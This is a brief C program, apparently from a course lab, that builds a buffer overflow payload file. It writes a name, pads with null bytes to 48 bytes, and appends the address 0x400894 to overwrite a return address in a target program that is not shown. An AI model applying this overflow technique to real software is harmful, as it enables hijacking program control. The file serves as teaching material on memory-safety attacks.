#include <stdio.h>

int main() {
    FILE *psFile;
    int i;
    unsigned long ulData;
    psFile = fopen("dataB", "w");

    fprintf(psFile, "Lakshit Ahuja");

    for (i = 0 ; i < (48 - 14); i++) 
        putc('\0', psFile);

    ulData = 0x400894;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    return 0;
}